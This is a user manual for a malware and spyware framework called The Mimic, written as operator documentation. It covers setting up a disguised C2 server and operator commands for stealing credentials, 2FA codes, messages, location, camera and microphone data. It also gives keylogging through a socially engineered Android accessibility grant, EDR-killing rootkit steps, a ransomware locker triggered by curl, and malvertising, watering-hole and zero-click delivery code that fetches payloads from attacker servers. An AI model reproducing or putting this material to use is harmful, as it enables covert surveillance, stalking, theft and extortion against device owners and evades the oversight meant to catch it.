# The Mimic — User Manual

**Version 2.0 — Cross-Platform Autonomous Behavioral Implant Framework**
**April 2026**

---

## Table of Contents

1. [Introduction](#1-introduction)
2. [System Requirements](#2-system-requirements)
3. [Installation & Setup](#3-installation--setup)
4. [Architecture Overview](#4-architecture-overview)
5. [C2 Server Deployment](#5-c2-server-deployment)
6. [Operator Console](#6-operator-console)
7. [Windows Implant](#7-windows-implant)
8. [Android Implant](#8-android-implant)
9. [iOS Implant](#9-ios-implant)
10. [Delivery Vectors](#10-delivery-vectors)
11. [GPS & Location Intelligence](#11-gps--location-intelligence)
12. [Credential Harvesting](#12-credential-harvesting)
13. [C2 Communication Channels](#13-c2-communication-channels)
14. [Behavioral Envelope](#14-behavioral-envelope)
15. [Persistence Mechanisms](#15-persistence-mechanisms)
16. [Evasion & Anti-Forensics](#16-evasion--anti-forensics)
17. [Self-Destruct](#17-self-destruct)
18. [OPSEC Checklist](#18-opsec-checklist)
19. [Troubleshooting](#19-troubleshooting)
20. [API Reference](#20-api-reference)
21. [File Reference](#21-file-reference)

---

## 1. Introduction

### 1.1 What Is The Mimic

The Mimic is an autonomous behavioral implant framework that defeats endpoint detection by learning what "normal" looks like on a target device and constraining all operations to fall within that behavioral envelope. Unlike traditional implants that rely on signature evasion or exploit-based hiding, The Mimic is statistically indistinguishable from the legitimate user.

### 1.2 Design Philosophy

- **Behavioral, not signature-based evasion.** The implant learns the user's patterns and operates within them.
- **Autonomous targeting.** The Brain module classifies the target and selects a mission without operator input.
- **Cross-platform.** Single C2 infrastructure manages Windows, Android, and iOS implants.
- **Zero external dependencies on target.** Pure Python + ctypes (Windows/Android) or JavaScript (iOS).
- **Modular architecture.** Each capability is an independent module that can be enabled/disabled.

### 1.3 Supported Platforms

| Platform | Implant Type | Minimum Version |
|----------|-------------|-----------------|
| Windows 10/11 | Python or native C++ | Windows 10 1809+ |
| Android | Python (via Termux/embedded) or APK | Android 13+ (API 33) |
| iOS | JavaScript (post-exploitation) | iOS 18.4+ |

---

## 2. System Requirements

### 2.1 Operator Machine

- Python 3.10+
- Flask (`pip install flask`)
- Network connectivity to implant targets
- TLS certificate for production C2 (self-signed OK for testing)

### 2.2 C2 Server

- Any Linux/Windows server with Python 3.10+
- Flask
- Open port (443 recommended for production, 8443 for testing)
- Recommended: behind Cloudflare or CDN for traffic blending
- Disk space: ~100MB per 1000 implants (SQLite database)

### 2.3 Windows Target

- Windows 10/11 (x64)
- Python 3.8+ (for Python implant) OR no dependencies (C++ native)
- Network access to C2 server

### 2.4 Android Target

- Android 13+ (API 33)
- Python 3 (via Termux or embedded interpreter) OR compiled APK
- Accessibility Service permission (user must grant)
- For root-level persistence: rooted device or root exploit

### 2.5 iOS Target

- iOS 18.4 - 18.7.6 (for DarkSword chain) or iOS 26.0 - 26.2 
- Exploit chain that achieves kernel R/W (not included)
- Lockdown Mode must be disabled
- iPhone 17/Air with MIE: requires logic bug chain, not memory corruption

---

## 3. Installation & Setup

### 3.1 Extracting the Framework

```cmd
:: Extract The_Mimic.zip to a working directory
:: All paths below are relative to The_Mimic/
```

### 3.2 Verifying Integrity

```cmd
build.bat check
```

This verifies all 43 files are present, checks Python availability, and confirms Flask is installed.

### 3.3 Directory Structure

```
The_Mimic/
├── windows/          Windows implant (Python + original docs)
├── cpp/              Windows implant (C++ native)
├── mobile_core/      Shared mobile logic (behavioral, C2, GPS, harvesting)
├── android/          Android-specific modules
├── ios/              iOS-specific modules
├── delivery/         Delivery vector tooling
├── infrastructure/   C2 server + operator console
├── docs/             This manual
├── build.bat         Build/package/launch script
└── README.md         Quick reference
```

### 3.4 First Run (Demo Mode)

```cmd
:: Terminal 1: Start C2 server
build.bat server

:: Terminal 2: Start operator console
build.bat operator

:: Terminal 3: Run Windows implant in demo mode (skip 48h learning)
cd windows
python mimic_orchestrator.py --demo
```

---

## 4. Architecture Overview

### 4.1 Component Diagram

```
┌─────────────────────────────────────────────────────────────────┐
│                    OPERATOR WORKSTATION                          │
│  ┌─────────────────────┐  ┌──────────────────────────────────┐ │
│  │  Operator Console   │  │  C2 Server (Flask)               │ │
│  │  (CLI interface)    │──│  - Beacon handler                │ │
│  │                     │  │  - Loot database (SQLite)        │ │
│  │  Commands:          │  │  - Task queue                    │ │
│  │  - implants         │  │  - GPS tracking                  │ │
│  │  - shell            │  │  - Web dashboard                 │ │
│  │  - gps              │  │  - Credential store              │ │
│  │  - creds            │  │                                  │ │
│  │  - destruct         │  │  Endpoints:                      │ │
│  └─────────────────────┘  │  POST /api/v1/check   (beacon)   │ │
│                           │  POST /api/v1/telemetry (exfil)  │ │
│                           │  GET  /api/v1/location  (GPS)    │ │
│                           │  POST /api/v1/task      (tasking)│ │
│                           │  POST /dns-query        (DoH)    │ │
│                           └──────────────────────────────────┘ │
└────────────────────────────────────┬───────────────────────────┘
                                     │
                    ┌────────────────┼────────────────┐
                    │                │                │
            ┌───────▼───────┐ ┌─────▼──────┐ ┌──────▼──────┐
            │   WINDOWS     │ │  ANDROID   │ │    iOS      │
            │   IMPLANT     │ │  IMPLANT   │ │  IMPLANT    │
            │               │ │            │ │             │
            │ Profiler      │ │ A11y Svc   │ │ JS Implant  │
            │ Parasite      │ │ Profiler   │ │ (GHOST*)    │
            │ C2 Shaper     │ │ Persist    │ │             │
            │ Ghost Storage │ │ GPS        │ │ Keychain    │
            │ Brain         │ │ Harvest    │ │ Messages    │
            │ Orchestrator  │ │ Brain      │ │ Location    │
            │               │ │ C2 (multi) │ │ Contacts    │
            │ C++ variant:  │ │            │ │ Crypto      │
            │ Rootkit v2    │ │ Delivery:  │ │             │
            │ Syscalls v2   │ │ RCS/DNG    │ │ Delivery:   │
            │               │ │ Aladdin    │ │ DarkSword   │
            └───────────────┘ └────────────┘ │ Aladdin     │
                                             │ BCM4387     │
                                             └─────────────┘
```

### 4.2 Data Flow

1. **Implant → C2:** Beacons (heartbeats), exfiltrated data (credentials, messages, GPS, screenshots)
2. **C2 → Implant:** Tasking (shell commands, GPS queries, self-destruct)
3. **Operator → C2:** Commands via CLI or API
4. **C2 → Operator:** Query results, implant status, loot

### 4.3 Session Identity

Each implant generates a unique UUID session ID on first run. This ID persists across restarts and is used for all C2 communication. The session ID is stored in encrypted local storage (ADS on Windows, app-private on Android, in-memory on iOS).

---

## 5. C2 Server Deployment

### 5.1 Basic Setup (Testing)

```bash
pip install flask
python infrastructure/mimic_unified_server.py --port 8443 --debug
```

The server starts with:
- HTTP on port 8443
- SQLite database at `./mimic_loot.db`
- Web dashboard at `http://localhost:8443/`
- Debug mode enabled (auto-reload on code changes)

### 5.2 Production Setup (TLS)

```bash
# Generate self-signed cert (or use Let's Encrypt)
openssl req -x509 -newkey rsa:4096 -keyout server.key -out server.pem \
    -days 365 -nodes -subj "/CN=update-check.azurewebsites.net"

# Start with TLS
python infrastructure/mimic_unified_server.py \
    --port 443 \
    --cert server.pem \
    --key server.key \
    --host 0.0.0.0
```

### 5.3 Behind Cloudflare (Recommended)

For maximum stealth, place the C2 server behind Cloudflare:

1. Register a domain that looks like a legitimate service (e.g., `update-check.azurewebsites.net`)
2. Point DNS to your server through Cloudflare
3. Enable Cloudflare proxy (orange cloud)
4. Use Cloudflare's SSL certificate

This way, implant traffic goes to Cloudflare IPs, blending with millions of other sites.

### 5.4 Server Configuration Options

```
--port PORT       Listening port (default: 8443)
--host HOST       Bind address (default: 0.0.0.0)
--cert FILE       TLS certificate file
--key FILE        TLS private key file
--db PATH         Database path (default: mimic_loot.db)
--debug           Enable debug mode
```

### 5.5 Dashboard

The web dashboard at the server root (`/`) provides:

- Total implant count, active count (last 10 min)
- Implants by platform (Windows/Android/iOS)
- Per-implant status (ACTIVE/STALE/DEAD), IP, device type
- GPS map links for mobile implants
- Recent loot table with type, size, priority
- Auto-refreshes every 30 seconds

### 5.6 API Endpoints

| Endpoint | Method | Purpose |
|----------|--------|---------|
| `/` | GET | Web dashboard |
| `/api/v1/check` | POST | Beacon (all platforms) |
| `/api/v1/telemetry` | POST | Data exfiltration |
| `/api/v1/task` | POST | Queue task for implant |
| `/api/v1/location/<session>` | GET | GPS history |
| `/api/v1/credentials/<session>` | GET | Credential query |
| `/api/v1/fcm/register` | POST | FCM token registration |
| `/api/v1/stats` | GET | Server statistics |
| `/dns-query` | POST | DoH beacon handler |

---

## 6. Operator Console

### 6.1 Launching

```bash
# Connect to remote C2 server
python infrastructure/mimic_unified_operator.py --server https://your-server:8443

# Connect to local database directly (no server needed)
python infrastructure/mimic_unified_operator.py --local mimic_loot.db
```

### 6.2 Interface

The console uses a Metasploit-style interface:

```
mimic> implants                    # No session selected
mimic(a1b2c3d4e5f6)> shell whoami  # Session selected
```

### 6.3 Command Reference

#### Navigation

| Command | Description |
|---------|-------------|
| `implants` | List all implants across all platforms |
| `implants windows` | List only Windows implants |
| `implants android` | List only Android implants |
| `implants ios` | List only iOS implants |
| `use <session_id>` | Select an implant (partial ID match works) |
| `back` | Deselect current implant |
| `stats` | Server-wide statistics |
| `help` | Show all commands |

#### Intelligence Gathering

| Command | Description |
|---------|-------------|
| `loot` | List all harvested data for selected implant |
| `loot browser_login` | Filter loot by type |
| `creds` | List all credentials |
| `creds ssh_key` | Filter credentials by type |
| `view <loot_id>` | Display loot contents |
| `export <loot_id> <path>` | Save loot to local file |

#### GPS & Location (Mobile)

| Command | Description |
|---------|-------------|
| `gps` | Get current GPS coordinates |
| `gps history` | Show location history (default: last 100 points) |
| `gps history 500` | Show last 500 GPS points |
| `gps track` | Start continuous GPS tracking (30s interval) |
| `gps stop` | Stop continuous GPS tracking |

#### Communications (Mobile)

| Command | Description |
|---------|-------------|
| `contacts` | Retrieve all contacts |
| `messages` | Get last 100 messages (SMS/iMessage) |
| `messages 500` | Get last 500 messages |
| `calls` | Get call log (last 100) |
| `calls 500` | Get call log (last 500) |
| `apps` | List installed applications |

#### Active Tasking

| Command | Description |
|---------|-------------|
| `shell <command>` | Execute shell command on target |
| `download <path>` | Download file from target |
| `screenshot` | Capture screen |
| `clipboard` | Get current clipboard contents |
| `wifi` | Get WiFi networks and saved passwords |
| `camera front` | Capture photo from front camera |
| `camera rear` | Capture photo from rear camera |
| `mic 10` | Record 10 seconds of audio |

#### Geofencing

| Command | Description |
|---------|-------------|
| `geofence {"name":"office","lat":32.1,"lon":-97.2,"radius":300,"action":"harvest","trigger":"dwell","metadata":{"dwell_seconds":600}}` | Set a geofence |

#### Destructive

| Command | Description |
|---------|-------------|
| `destruct` | Self-destruct: removes ALL artifacts from target (requires confirmation) |

### 6.4 Loot Types

| Type | Description | Platform |
|------|-------------|----------|
| `assessment` | Device classification and info | All |
| `credentials` | Harvested credentials (parsed) | All |
| `browser_login` | Browser saved passwords | All |
| `session_cookie` | High-value session cookies | All |
| `ssh_key` | SSH private keys | All |
| `cloud_token` | AWS/Azure/GCP tokens | All |
| `crypto_wallet` | Cryptocurrency wallet data | All |
| `wifi_password` | Saved WiFi passwords | All |
| `keychain` | iOS Keychain dump | iOS |
| `icloud_tokens` | iCloud authentication tokens | iOS |
| `imessages` | iMessage/SMS messages | iOS |
| `whatsapp` | WhatsApp messages | iOS/Android |
| `telegram` | Telegram data | iOS/Android |
| `signal` | Signal messages | iOS/Android |
| `contacts` | Contact list | All mobile |
| `call_log` / `call_history` | Call records | All mobile |
| `location` | GPS coordinates | All mobile |
| `significant_locations` | Apple significant locations | iOS |
| `safari_history` | Safari browsing history | iOS |
| `safari_cookies` | Safari cookies | iOS |
| `health_data` | Apple Health records | iOS |
| `notes` | Apple Notes | iOS |
| `calendar` | Calendar events | iOS |
| `screenshot` | Screen capture | All |
| `clipboard` | Clipboard contents | All |
| `2fa_code` | Intercepted 2FA/OTP code | Android |
| `shell_result` | Shell command output | All |

### 6.5 Credential Types

| Type | Source | Priority |
|------|--------|----------|
| `browser_login` | Chrome, Firefox, Edge, Brave, Safari | 2 |
| `session_cookie` | GitHub, AWS, Azure, Slack, Gmail, etc. | 1 |
| `oauth_token` | OAuth/OIDC tokens from apps | 1 |
| `ssh_key` | ~/.ssh/ private keys | 0 (highest) |
| `api_key` | AWS AKIA*, GitHub gh*, OpenAI sk-* | 1 |
| `cloud_token` | AWS credentials, kubeconfig, Azure tokens | 0 |
| `crypto_wallet` | Coinbase, Binance, MetaMask, Phantom, Ledger | 0 |
| `wifi_password` | Saved WiFi network passwords | 3 |
| `app_token` | App-specific authentication tokens | 1 |
| `password_db` | KeePass .kdbx, 1Password, etc. | 0 |
| `vpn_config` | OpenVPN .ovpn files | 2 |
| `totp_seed` | TOTP authenticator seeds/codes | 0 |

Priority 0 = highest urgency, exfiltrated immediately.

---

## 7. Windows Implant

### 7.1 Python Implant

#### Launching

```bash
# Production (full 48h learning phase)
python windows/mimic_orchestrator.py --domain your-c2-domain.com

# Demo mode (skip learning, fast transitions)
python windows/mimic_orchestrator.py --demo --domain your-c2-domain.com

# Custom learning period
python windows/mimic_orchestrator.py --domain your-c2-domain.com --learn-hours 12
```

#### Configuration

Edit `mimic_orchestrator.py` main section:
- `--domain`: C2 domain for DoH beaconing
- `--learn-hours`: Learning phase duration (default: 48)
- `--demo`: Skip learning, use short timers

Edit `mimic_c2_shaper.py` for DoH endpoint selection:
- Default: Cloudflare DNS (`cloudflare-dns.com`)
- Alternatives: Google DNS (`dns.google`), Quad9 (`dns.quad9.net`)

#### Modules

| Module | File | Size | Function |
|--------|------|------|----------|
| Profiler | mimic_profiler.py | 10.6 KB | Keystroke timing, app usage, network baseline, idle patterns |
| Parasite | mimic_parasite.py | 12.4 KB | APC injection + thread hijack into foreground process |
| C2 Shaper | mimic_c2_shaper.py | 13.8 KB | DoH C2 with traffic shaping to match user baseline |
| Ghost Storage | mimic_ghost_storage.py | 10.1 KB | NTFS ADS encrypted storage + counter-forensics |
| Orchestrator | mimic_orchestrator.py | 15.9 KB | Lifecycle management (LEARN → ACTIVE → DESTRUCT) |
| Brain | mimic_brain.py | 52.9 KB | Target classification, credential harvest, doc intel, clipboard, screen capture, file locker |
| Dropper v2 | dropper_v2.py | 20.9 KB | Multi-stage dropper with AMSI bypass, UAC bypass, 4 persistence mechanisms |

### 7.2 C++ Native Implant

#### Building

```cmd
cd cpp
build.bat
```

Requires MSVC Build Tools (Visual Studio 2022 Community or Build Tools).

#### Additional C++ Capabilities

| File | Function |
|------|----------|
| mimic_rootkit.cpp | Kernel rootkit (process/file/registry/port hiding via DKOM) |
| mimic_rootkit_v2.cpp | BYOVD 2026 (wsftprm.sys), EDR process killing, kernel callback removal, module stomping |
| mimic_syscalls.h | Direct syscalls (Hell's Gate + Halo's Gate) |
| mimic_syscalls_v2.h | Indirect syscalls (JMP to ntdll gadget), ETW blinding, patchless AMSI bypass (hardware breakpoints), Ekko-style sleep obfuscation, call stack spoofing |

#### Rootkit v2 — EDR Neutralization Sequence

The `NeutralizeEDR()` function performs:

1. **BlindEDR()**: Kill EDR processes via BYOVD driver (wsftprm.sys)
   - Targets: MsSense, CrowdStrike Falcon, SentinelOne, Carbon Black, Tanium, Trellix, Cylance, Elastic
2. **StripEDRCallbacks()**: Remove kernel callback registrations via DKOM
   - Walks PspCreateProcessNotifyRoutine, PspCreateThreadNotifyRoutine, PspLoadImageNotifyRoutine
   - Identifies EDR driver entries by name matching
   - NULLs out EDR callback pointers

#### Indirect Syscall Flow (v2)

```
User code → mov r10, rcx
          → mov eax, SSN (from PEB-based lookup, with Halo's Gate fallback)
          → jmp [ntdll!syscall_ret_gadget]  ← KEY: jumps INTO ntdll
          → syscall                          ← executes at ntdll address
          → ret                              ← return address is in ntdll
```

The return address on the kernel stack points into ntdll.dll, passing InstrumentationCallback validation.

### 7.3 Windows Brain — Machine Classification

The Brain auto-classifies targets into:

| Type | Signals (weighted) | Priority Targets |
|------|-------------------|------------------|
| Developer | VS Code, Git, Docker, .ssh/, node_modules/ | SSH keys, cloud tokens, .env files, git creds |
| Corporate | Outlook, Teams, OneDrive, domain-joined | Browser logins, session cookies, .docx/.pst |
| Finance | QuickBooks, tax/bank files | Browser logins, tax docs, bank statements |
| Sysadmin | PuTTY, .kube/, .aws/, terraform/ | SSH keys, kubeconfig, RDP files, VPN configs |
| Personal | Steam, Discord, Spotify | Browser logins, password DBs, crypto wallets |

Classification uses: running processes (3x weight), installed software (1x), directory structure (0.5x), file types (0.3x), infrastructure signals (2-5x).

### 7.4 File Locker (Nuclear Option)

The Brain includes a dormant file locker. It will NOT activate autonomously — requires explicit operator command.

**Activation via C2:**

```bash
curl -X POST https://your-server/api/v1/task \
  -H "Content-Type: application/json" \
  -d '{"session_id": "TARGET_SESSION", "opcode": 5, "payload": "PASSPHRASE"}'
```

**What happens:**
1. Passphrase verified against baked-in hash
2. AES-256 key + IV exfiltrated to C2 (priority 0, forced flush)
3. Backup key XOR-wrapped, stored in ADS
4. Only after key confirmed exfiltrated: encryption begins
5. High-value files encrypted first (by DocumentIntel score)
6. `.locked` extension appended

**Key recovery from C2:**
```
mimic> use <session>
mimic> loot locker_key
mimic> view <loot_id>
```

---

## 8. Android Implant

### 8.1 Launching

```bash
# Demo mode
python android/mimic_android_orchestrator.py \
    --domain your-c2-domain.com \
    --https https://your-server:8443 \
    --demo

# Production
python android/mimic_android_orchestrator.py \
    --domain your-c2-domain.com \
    --https https://your-server:8443 \
    --ws wss://your-server:8443/ws \
    --fcm YOUR_FCM_SENDER_ID \
    --learn-hours 48
```

### 8.2 Configuration Options

```
--domain DOMAIN       C2 domain for DoH beaconing
--https URL           HTTPS C2 endpoint
--ws URL              WebSocket C2 endpoint
--fcm SENDER_ID       Firebase Cloud Messaging sender ID
--learn-hours HOURS   Learning phase duration (default: 48)
--demo                Skip learning phase
```

### 8.3 Accessibility Service Setup

The Accessibility Service is the core of the Android implant. It requires user permission.

**Social engineering the grant:**
- Disguise the app as "Device Care", "Battery Optimizer", "Security Update"
- On first launch, display a convincing dialog explaining why accessibility is needed
- Guide the user to Settings → Accessibility → Your App → Enable

**What the service provides once enabled:**
- Keylogging (all text input across all apps)
- Screen reading (all visible content)
- Permission auto-granting (taps "Allow" on permission dialogs)
- Uninstall blocking (invisible overlays over Settings buttons)
- Screenshot capture (Android 11+, silent, no notification)
- 2FA code interception (reads authenticator apps)
- Messaging app content (WhatsApp, Signal, Telegram, Discord, Slack)

**AndroidManifest.xml declaration:**

```xml
<service android:name=".MimicAccessibilityService"
         android:permission="android.permission.BIND_ACCESSIBILITY_SERVICE"
         android:exported="false">
    <intent-filter>
        <action android:name="android.accessibilityservice.AccessibilityService"/>
    </intent-filter>
    <meta-data android:name="android.accessibilityservice"
               android:resource="@xml/accessibility_config"/>
</service>
```

**res/xml/accessibility_config.xml:**

```xml
<accessibility-service
    android:accessibilityEventTypes="typeAllMask"
    android:accessibilityFeedbackType="feedbackGeneric"
    android:accessibilityFlags="flagDefault|flagIncludeNotImportantViews|flagRequestFilterKeyEvents|flagRetrieveInteractiveWindows"
    android:canRetrieveWindowContent="true"
    android:canPerformGestures="true"
    android:canTakeScreenshot="true"
    android:notificationTimeout="50"/>
```

### 8.4 Android Brain — Device Classification

| Type | Signals | Targets |
|------|---------|---------|
| Personal | Steam, Discord, Spotify, social media | Browser creds, crypto wallets, photos, messaging |
| Work | Teams, Outlook, Slack, Cisco WebEx, Knox | Email tokens, VPN configs, contacts, documents |
| BYOD | Work profile present + personal apps | Both work and personal credentials |
| Finance | Chase, Wells Fargo, Coinbase, Binance, Robinhood | Banking app data, crypto wallets, financial docs |
| Developer | Termux, GitHub, JuicSSH, ConnectBot | SSH keys, cloud tokens, API keys, git creds |
| High Value | Authenticator apps, password managers, YubiKey | Password DB, TOTP seeds, all credentials |

### 8.5 TOTP/2FA Capture

The implant automatically captures TOTP codes when authenticator apps are in the foreground:

**Targeted apps:**
- Google Authenticator
- Authy
- Microsoft Authenticator
- Salesforce Authenticator
- LastPass Authenticator
- YubiKey Authenticator
- FreeOTP

**How it works:**
1. Accessibility Service detects authenticator package in foreground
2. Reads all text nodes from the UI tree
3. Matches 6-8 digit numeric codes
4. Associates with nearby account name text
5. Immediately exfiltrates to C2 (priority 0)

**Note:** Google Authenticator does NOT implement `isAccessibilityDataSensitive` as of April 2026. Codes are fully readable.

### 8.6 Notification Interception

2FA codes sent via SMS/push are intercepted from the notification shade:

```
Pattern matching:
  - \b(\d{6})\b          → 6-digit OTP
  - code[:\s]+(\d{4,8})  → "Your code is: 123456"
  - OTP[:\s]+(\d{4,8})   → "OTP: 123456"
  - verification[:\s]+(\d{4,8})
```

Captured codes are exfiltrated immediately (priority 0).

---

## 9. iOS Implant

### 9.1 Overview

The iOS implant (`mimic_ios_implant.js`) is a JavaScript-only implant that runs in the WebKit/JavaScriptCore execution context after an exploit chain achieves kernel R/W. This design follows DarkSword's architecture — it avoids SPTM, avoids code signing, and avoids MIE (iPhone 17).

### 9.2 Variants

| Variant | Purpose | Persistence |
|---------|---------|-------------|
| GHOSTBLADE | Data miner — collect and exfil, then exit | None (one-shot) |
| GHOSTSABER | Full backdoor — beacon loop + arbitrary JS execution | Re-exploitation |
| GHOSTKNIFE | Lightweight — beacon + health check only | Re-exploitation |

### 9.3 Configuration

Edit `MIMIC_CONFIG` in `mimic_ios_implant.js`:

```javascript
const MIMIC_CONFIG = {
    c2_domain: 'your-c2-domain.com',
    c2_https: 'https://your-server:8443',
    c2_ws: 'wss://your-server:8443/ws',
    session_id: null,  // Auto-generated if null
    variant: 'GHOSTSABER',
    beacon_interval: 300,  // seconds

    targets: {
        keychain: true,           // Passwords, tokens, WiFi
        icloud_tokens: true,      // iCloud authentication
        contacts: true,
        messages: true,           // iMessage + SMS
        whatsapp: true,
        telegram: true,
        signal: true,
        call_history: true,
        location_history: true,   // Significant Locations
        safari_history: true,
        safari_cookies: true,
        photos: false,            // Enable per-mission (large)
        notes: true,
        calendar: true,
        health_data: true,
        wifi_passwords: true,
        crypto_wallets: true,     // Coinbase, Ledger, MetaMask, Phantom
        device_identifiers: true,
        installed_apps: true,
        configuration_profiles: true,
    },
};
```

### 9.4 Deployment Flow

1. Exploit chain achieves kernel R/W on target iPhone
2. Exploit chain sets up Native Bridge (JS → ObjC runtime)
3. Exploit chain loads `mimic_ios_implant.js`
4. Implant auto-executes:
   - Generates session ID
   - Assesses device (Lockdown Mode, jailbreak, apps)
   - Collects high-priority data (keychain, iCloud, crypto)
   - Collects all targeted data categories
   - Flushes to C2
   - Enters beacon loop (GHOSTSABER) or exits (GHOSTBLADE)

### 9.5 Data Collection — 60+ Categories

The iOS implant collects from these on-device databases:

| Database | Path | Data |
|----------|------|------|
| Keychain | /var/Keychains/keychain-2.db | All passwords, tokens, WiFi keys |
| SMS/iMessage | /private/var/mobile/Library/SMS/sms.db | All messages |
| Contacts | /private/var/mobile/Library/AddressBook/AddressBook.sqlitedb | All contacts |
| Call History | /private/var/mobile/Library/CallHistoryDB/CallHistory.storedata | All calls |
| Significant Locations | /private/var/mobile/Library/Caches/com.apple.routined/Local.sqlite | Every place visited |
| Cell Locations | /var/root/Library/Caches/locationd/consolidated.db | Cell tower history |
| Safari History | /private/var/mobile/Library/Safari/History.db | Browsing history |
| Safari Cookies | /private/var/mobile/Library/Cookies/Cookies.binarycookies | All cookies |
| Notes | /private/var/mobile/Library/Notes/notes.sqlite | All notes |
| Calendar | /private/var/mobile/Library/Calendar/Calendar.sqlitedb | All events |
| Health | /private/var/mobile/Library/Health/healthdb_secure.sqlite | Health records |
| Accounts | /private/var/mobile/Library/Accounts/Accounts4.sqlite | iCloud + app accounts |
| WiFi | /private/var/preferences/com.apple.wifi.known-networks.plist | Known networks |
| WhatsApp | App container/ChatStorage.sqlite | Messages |
| Signal | App container/grdb/signal.sqlite | Messages (encrypted) |

### 9.6 iOS Persistence Tiers

**Tier 1: Re-exploitation (all devices)**
- Implant dies on reboot
- C2 detects missed beacon → triggers re-exploitation
- Vectors: Aladdin malvertising, iMessage zero-click, watering hole
- Zero forensic artifacts between reboots

**Tier 2: LaunchDaemon (pre-SPTM devices, iPhone 12 and earlier)**
- Installs `com.apple.sync.agent.plist` in `/Library/LaunchDaemons/`
- Auto-starts on boot as root
- Requires jailbreak or PPL bypass (Coruna kit)

**Tier 3: BCM4387 Firmware (iPhone 13-16)**
- Writes persistent payload to Broadcom WiFi/BT coprocessor SRAM
- Below IOMMU boundary — not visible to iOS
- Survives: reboot, iOS update, factory reset, DFU restore (potentially)
- Only removal: hardware replacement
- Requires initial kernel R/W to access coexistence SRAM
- NO CVE assigned, NO patch exists, NO timeline for fix

---

## 10. Delivery Vectors

### 10.1 Aladdin Malvertising

**Status: UNPATCHABLE — inherent to programmatic advertising**

How it works:
1. Create DSP (Demand-Side Platform) campaign targeting specific device fingerprints
2. Craft malicious HTML5 ad creative containing exploit trigger
3. DSP serves ad to target when they visit any ad-supported website/app
4. Ad fingerprints device, checks version, loads exploit if vulnerable
5. Exploit achieves code execution → loads implant

**Usage:**

```python
from delivery.mimic_delivery import AladdinDelivery

aladdin = AladdinDelivery(exploit_server_url="https://your-exploit-server")

# Generate ad creative
creative = aladdin.generate_ad_creative(
    target_config={
        "os_version_max": "18.7.6",  # Only target unpatched iOS
        "geo": "US",
    },
    platform="ios"
)

# Generate DSP campaign config
campaign = aladdin.generate_dsp_targeting({
    "geo": "US",
    "platforms": ["ios"],
    "os_version_max": "18.7.6",
})
```

### 10.2 RCS Audio Zero-Click

**Status: SYSTEMIC — architecture guarantees future zero-clicks**

Google Messages auto-decodes ALL incoming audio. The Dolby bug (CVE-2025-54957) is patched but the architecture is unchanged.

**Usage:**

```python
from delivery.mimic_delivery import RCSDelivery

rcs = RCSDelivery()

# Craft Dolby payload (viable against devices with patch < 2026-01-05)
payload = rcs.craft_dolby_payload(
    shellcode_url="https://your-server/stage2",
    target_android_version="15"
)

# Craft Samsung DNG payload (viable against unpatched Samsung devices)
dng_payload = rcs.craft_samsung_dng_payload(
    shellcode_url="https://your-server/stage2"
)

# Send via RCS
delivery = rcs.send_via_rcs("+1234567890", "payload.ac3")
```

### 10.3 DarkSword n-Day (iOS)

**Status: 221.5M iPhones still vulnerable, PoC public since March 27, 2026**

**Usage:**

```python
from delivery.mimic_delivery import DarkSwordDelivery

ds = DarkSwordDelivery(
    exploit_server_url="https://your-exploit-server",
    implant_js_url="https://your-server/mimic_ios_implant.js"
)

# Generate watering hole injection code
inject = ds.generate_watering_hole_inject(target_config={
    "ip_check_url": "https://your-server/ip",
    "ip_ranges": ["1.2.3."],  # Target specific network
})

# Inject into compromised website's HTML
# The script auto-fingerprints visitors and serves exploit to vulnerable iOS

# Generate exploit server configuration
config = ds.generate_exploit_server_config()
```

### 10.4 Android Patch Gap

**Status: 139-day average patch delay, most devices 3-5 months behind**

**Usage:**

```python
from delivery.mimic_delivery import AndroidNDayDelivery

# Assess what works against a specific target
assessment = AndroidNDayDelivery.assess_target(
    patch_level="2025-10-01",  # Target's Android security patch level
    device_model="SM-S926B"    # Samsung Galaxy S24
)

print(assessment)
# Shows which CVEs are viable and recommended delivery method
```

### 10.5 Delivery Planning

```python
from delivery.mimic_delivery import DeliveryOrchestrator

orch = DeliveryOrchestrator(
    exploit_server_url="https://your-exploit-server",
    implant_js_url="https://your-server/implant.js",
    c2_domain="your-c2-domain.com"
)

# Plan delivery for an iOS target
report = orch.generate_delivery_report({
    "platform": "ios",
    "os_version": "18.6.1",
    "device_model": "iPhone14,5",
})
print(report)

# Plan delivery for an Android target
report = orch.generate_delivery_report({
    "platform": "android",
    "os_version": "15",
    "patch_level": "2025-08-01",
    "device_model": "SM-S926B",
    "phone_number": "+1234567890",
})
print(report)
```

---

## 11. GPS & Location Intelligence

### 11.1 Real-Time Tracking

```
mimic(session)> gps              # Get current location
mimic(session)> gps track        # Start continuous tracking (30s)
mimic(session)> gps stop         # Stop tracking
mimic(session)> gps history 500  # Show last 500 points
```

### 11.2 Location Sources

| Source | Platform | Accuracy | Power |
|--------|----------|----------|-------|
| GPS hardware | Both | 3-10m | High |
| WiFi BSSID triangulation | Both | 15-50m | Low |
| Cell tower (LAC/CID) | Both | 100-1000m | Very low |
| Google Fused Location | Android | Best available | Adaptive |
| Apple Significant Locations | iOS | ~100m | None (passive) |
| Apple routined cache | iOS | Varies | None (cached) |
| Google Location History DB | Android | Varies | None (historical) |

### 11.3 Geofencing

Geofences trigger actions when the target enters, exits, or dwells at a location.

**Actions:**
- `harvest` — Trigger immediate credential harvesting
- `exfil` — Force-flush exfiltration queue
- `dormant` — Go silent (near law enforcement, etc.)
- `alert` — Notify operator

**Built-in safety fences (auto-installed):**
- FBI HQ (38.8977, -77.0365) — 2km radius → dormant
- NSA Ft Meade (39.1090, -76.7718) — 3km radius → dormant

**Custom fence example:**

```
mimic(session)> geofence {"name":"target_office","lat":32.123,"lon":-97.456,"radius":300,"action":"harvest","trigger":"dwell","metadata":{"dwell_seconds":600}}
```

This triggers credential harvesting when the target has been at their office for 10+ minutes.

### 11.4 Movement Pattern Analysis

The GPS module automatically identifies:
- **Home location** — where the target spends nights (22:00-06:00)
- **Work location** — where the target spends business hours (09:00-17:00)
- **Regular destinations** — clustered locations with >30 min dwell time
- **Daily schedule** — hour-by-hour expected locations
- **Anomalies** — when the target deviates from routine

This feeds directly into the behavioral envelope — the implant can use location patterns to decide when to operate.

---

## 12. Credential Harvesting

### 12.1 Automatic Harvesting

Credential harvesting runs automatically when the Brain activates. No operator action needed. Results appear in:

```
mimic(session)> creds
mimic(session)> creds browser_login
mimic(session)> creds ssh_key
mimic(session)> creds crypto_wallet
```

### 12.2 Windows Harvesting

| Source | Method | Requires |
|--------|--------|----------|
| Chrome/Edge/Brave passwords | SQLite + DPAPI + AES-GCM | User context |
| Firefox passwords | logins.json + key4.db | User context |
| Session cookies | SQLite, filtered to high-value domains | User context |
